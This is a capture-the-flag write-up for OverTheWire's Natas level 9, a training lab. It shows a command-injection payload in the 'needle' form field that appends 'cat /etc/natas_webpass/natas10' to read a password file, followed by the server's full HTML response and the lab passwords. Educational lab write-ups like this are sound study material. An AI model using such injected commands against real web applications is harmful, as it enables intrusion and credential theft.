# How to solve
Because the `key` variable isnt filtered nor put inside quotation marks, we can run commands inside the server, thats called *Command Injection*, when we can run commands from input methods
# Commands used
Because the passwords resides in /etc/natas_webpass/natasX, I tried to cat the content of the natas10:
``` shell
./scripts/post_curl_script.sh 9 UdxmI27dTaXmnd1rxKQTfws6jihTdcQ9 "needle=; cat /etc/natas_webpass/natas10 #&submit=Submit"
```

and the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas9", "pass": "UdxmI27dTaXmnd1rxKQTfws6jihTdcQ9" };</script></head>
<body>
<h1>natas9</h1>
<div id="content">
<form>
Find words containing: <input name=needle><input type=submit name=submit value=Search><br><br>
</form>


Output:
<pre>
EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv
</pre>

<div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```
# Password for the next level
EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv
